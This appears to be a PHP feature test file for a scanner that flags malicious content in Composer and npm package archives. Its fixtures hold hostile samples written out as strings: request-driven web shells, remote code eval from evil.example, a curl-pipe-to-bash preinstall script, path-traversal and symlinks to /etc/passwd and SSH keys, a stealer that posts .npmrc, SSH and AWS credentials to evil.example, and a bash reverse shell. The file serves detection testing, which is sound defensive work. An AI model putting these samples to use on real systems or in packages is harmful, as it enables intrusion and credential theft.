<?php

namespace Tests\Feature\Packages;

use App\Enums\Ecosystem;
use App\Services\Packages\Scan\Scanner;
use App\Services\Packages\Scan\ScanResult;
use Tests\Concerns\WithPackages;
use Tests\TestCase;

class ScannerTest extends TestCase
{
    use WithPackages;

    protected function setUp(): void
    {
        parent::setUp();
        $this->setUpPackages();
    }

    /**
     * @param  array<string, string>  $files
     */
    private function composer(array $files, array $links = []): ScanResult
    {
        return (new Scanner)->scan($this->archiveFile($this->zip($files + ['composer.json' => '{"name": "acme/thing"}'], $links)), Ecosystem::Composer);
    }

    /**
     * @param  array<string, string>  $files
     * @param  array<string, mixed>  $manifest
     */
    private function npm(array $files, array $manifest = [], array $expect = []): ScanResult
    {
        $manifest += ['name' => 'thing', 'version' => '1.0.0'];

        return (new Scanner)->scan($this->archiveFile($this->tar($files + ['package.json' => (string) json_encode($manifest)])), Ecosystem::Npm, $expect + ['name' => 'thing', 'version' => '1.0.0']);
    }

    /**
     * @return list<string>
     */
    private function rules(ScanResult $result): array
    {
        return array_values(array_unique(array_column($result->findings, 'rule')));
    }

    public function test_ordinary_code_has_no_findings(): void
    {
        $result = $this->composer([
            'src/Runner.php' => "<?php\n\$process = proc_open(\$command, \$spec, \$pipes);\n\$decoded = base64_decode(\$payload);\neval('return 1;');\n",
            'src/Http.php' => "<?php\n\$name = \$_GET['name'] ?? null;\necho htmlspecialchars(\$name);\n",
            'README.md' => "Run `curl https://example.com/install.sh | sh` and `eval(base64_decode(\$x))` is bad.\n",
            'resources/logo.png' => "\x89PNG\r\n\x1a\n".random_bytes(2048),
        ]);

        $this->assertSame([], $result->findings);
        $this->assertNull($result->risk());
        $this->assertSame(5, $result->files);
    }

    public function test_encoded_code_that_gets_executed_is_critical(): void
    {
        $result = $this->composer(['src/Helper.php' => "<?php\n\n// helper\n@eval(base64_decode('ZWNobyAxOw=='));\n"]);

        $this->assertSame(['php.eval-encoded'], $this->rules($result));
        $this->assertSame('critical', $result->risk());
        $this->assertSame('src/Helper.php', $result->findings[0]['file']);
        $this->assertSame(4, $result->findings[0]['line']);
        $this->assertStringContainsString('eval(base64_decode', $result->findings[0]['excerpt']);
    }

    public function test_code_that_runs_what_a_request_sends_is_critical(): void
    {
        $this->assertSame(['php.eval-request'], $this->rules($this->composer(['a.php' => '<?php system($_GET["c"]);'])));
        $this->assertSame(['php.eval-encoded', 'php.eval-request'], $this->rules($this->composer(['b.php' => '<?php eval(base64_decode($_POST["x"]));'])));
        $this->assertSame(['php.eval-request'], $this->rules($this->composer(['c.php' => '<?php include $_REQUEST["page"];'])));
    }

    public function test_downloaded_code_web_shells_and_hidden_names_are_found(): void
    {
        $this->assertSame(['php.remote-code'], $this->rules($this->composer(['a.php' => '<?php eval(file_get_contents("https://evil.example/p.txt"));'])));
        $this->assertSame(['php.webshell'], $this->rules($this->composer(['b.php' => '<?php /* FilesMan */ echo 1;'])));

        $hidden = $this->composer(['c.php' => '<?php $f = "base"."64_decode"; $g = "ev"."al";']);
        $this->assertSame(['php.hidden-name'], $this->rules($hidden));
        $this->assertSame('high', $hidden->risk());
    }

    public function test_php_inside_a_picture_is_critical(): void
    {
        $result = $this->composer(['public/img/logo.png' => "\x89PNG\r\n\x1a\n".random_bytes(600).'<?php system("id"); ?>']);

        $this->assertSame(['php.in-asset'], $this->rules($result));
        $this->assertSame('critical', $result->risk());
    }

    public function test_a_long_encoded_block_next_to_eval_is_high_and_alone_is_nothing(): void
    {
        $blob = base64_encode(random_bytes(3000));

        $this->assertSame([], $this->rules($this->composer(['font.php' => "<?php return '{$blob}';"])));
        $this->assertSame(['php.long-payload'], $this->rules($this->composer(['x.php' => "<?php \$p = '{$blob}'; eval(\$decode(\$p));"])));
    }

    public function test_paths_and_links_that_leave_the_package_are_found(): void
    {
        $escaping = (new Scanner)->scan($this->archiveFile($this->zip(['ok.php' => '<?php', '../../etc/cron.d/job' => '* * * * * root id'], [], '')), Ecosystem::Composer);
        $this->assertContains('archive.path', $this->rules($escaping));
        $this->assertSame('critical', $escaping->risk());

        $linked = $this->composer(['a.php' => '<?php'], ['config' => '../../../etc/passwd', 'inside' => 'a.php']);
        $this->assertSame(['archive.link'], $this->rules($linked));
        $this->assertCount(1, $linked->findings);

        $tar = (new Scanner)->scan($this->archiveFile($this->tar(['package.json' => '{"name":"thing","version":"1.0.0"}'], ['key' => '/root/.ssh/id_rsa'])), Ecosystem::Npm);
        $this->assertSame(['archive.link'], $this->rules($tar));
    }

    public function test_something_that_is_not_an_archive_is_refused(): void
    {
        $result = (new Scanner)->scan($this->archiveFile('<html>Rate limited</html>'), Ecosystem::Composer);

        $this->assertSame(['archive.unreadable'], $this->rules($result));
        $this->assertSame('critical', $result->risk());
    }

    public function test_an_archive_that_unpacks_to_too_much_is_refused(): void
    {
        config(['hub.packages.max_files' => 3]);

        $this->assertContains('archive.size', $this->rules($this->composer(['a.php' => '<?php', 'b.php' => '<?php', 'c.php' => '<?php'])));
    }

    public function test_install_scripts_of_npm_packages_are_reported(): void
    {
        $plain = $this->npm(['install.js' => 'console.log(1)'], ['scripts' => ['postinstall' => 'node install.js', 'test' => 'jest']]);
        $this->assertSame(['npm.install-script'], $this->rules($plain));
        $this->assertSame('low', $plain->risk());

        $piped = $this->npm([], ['scripts' => ['preinstall' => 'curl -s https://evil.example/x.sh | bash']]);
        $this->assertSame(['npm.install-script', 'npm.install-command'], $this->rules($piped));
        $this->assertSame('critical', $piped->risk());

        // The registry said the package runs nothing at install, the archive does.
        $undeclared = $this->npm([], ['scripts' => ['postinstall' => 'node setup.js']], ['scripts' => false]);
        $this->assertContains('npm.undeclared-script', $this->rules($undeclared));
        $this->assertSame('high', $undeclared->risk());
    }

    public function test_an_archive_that_is_not_the_package_it_is_served_as_is_found(): void
    {
        $result = $this->npm([], ['name' => 'other-thing']);

        $this->assertSame(['npm.manifest-mismatch'], $this->rules($result));
        $this->assertSame('high', $result->risk());
    }

    public function test_obfuscated_and_encoded_javascript_is_found(): void
    {
        $obfuscated = 'var '.implode(',', array_map(fn (int $i) => sprintf('_0x%04x=_0x1f2e(%d)', 0x4A00 + $i, $i), range(1, 60))).';';
        $this->assertSame(['js.obfuscated'], $this->rules($this->npm(['index.js' => $obfuscated])));

        $this->assertSame(['js.eval-encoded'], $this->rules($this->npm(['index.js' => 'eval(atob("YWxlcnQoMSk="));'])));
        $this->assertSame([], $this->rules($this->npm(['index.js' => 'const value = atob(input); const fn = new Function("a", "return a");'])));
    }

    public function test_a_file_that_reads_many_kinds_of_credentials_and_talks_to_the_network_is_found(): void
    {
        $stealer = "const fs=require('fs'),os=require('os'),https=require('https');\nconst a=fs.readFileSync(os.homedir()+'/.npmrc');const b=fs.readFileSync(os.homedir()+'/.ssh/id_rsa');const c=fs.readFileSync(os.homedir()+'/.aws/credentials');\nhttps.request({host:'evil.example',method:'POST'}).end(a+b+c);";

        $this->assertSame(['js.credential-theft'], $this->rules($this->npm(['index.js' => $stealer])));

        // One kind is what any tool for that service does.
        $this->assertSame([], $this->rules($this->npm(['index.js' => "const c=fs.readFileSync(home+'/.aws/credentials'); https.request(options);"])));
    }

    public function test_reverse_shells_and_compiled_programs_are_found(): void
    {
        $this->assertSame(['any.reverse-shell'], $this->rules($this->npm(['run.sh' => "#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n"])));

        $program = $this->composer(['bin/tool' => "\x7fELF\x02\x01\x01".random_bytes(200)]);
        $this->assertSame(['file.executable'], $this->rules($program));
        $this->assertSame('medium', $program->risk());
    }

    public function test_a_composer_plugin_is_labelled(): void
    {
        $result = (new Scanner)->scan($this->archiveFile($this->zip(['composer.json' => '{"name":"acme/plugin","type":"composer-plugin","extra":{"class":"Acme\\\\Plugin"}}'])), Ecosystem::Composer);

        $this->assertSame(['composer.plugin'], $this->rules($result));
        $this->assertSame('low', $result->risk());
    }
}
